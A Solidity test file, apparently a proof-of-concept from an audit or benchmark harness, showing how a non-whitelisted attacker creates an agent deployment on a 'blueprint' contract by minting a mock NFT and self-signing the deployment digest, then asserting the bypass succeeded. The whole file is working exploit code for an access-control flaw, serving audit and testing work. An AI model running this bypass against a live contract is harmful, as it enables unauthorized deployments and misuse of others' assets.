// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L02_r2 is ExhibitHarness {
    function _sign(uint256 pk, bytes32 digest) internal pure returns (bytes memory) {
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        MockERC721 nft = new MockERC721();
        uint256 tokenId = 424242;
        nft.mint(attacker, tokenId);
        blueprint.setNFTContractAddress(address(nft));

        bytes32 pid = keccak256(abi.encodePacked("attacker-project", block.timestamp, attacker));
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            pid,
            proposal,
            address(0),
            url,
            _sign(pk, blueprint.getRequestDeploymentDigest(pid, proposal, url)),
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgentWithSigWithNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 2, "NFT token not marked Pickup");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "deployment request not created"
        );
    }
}

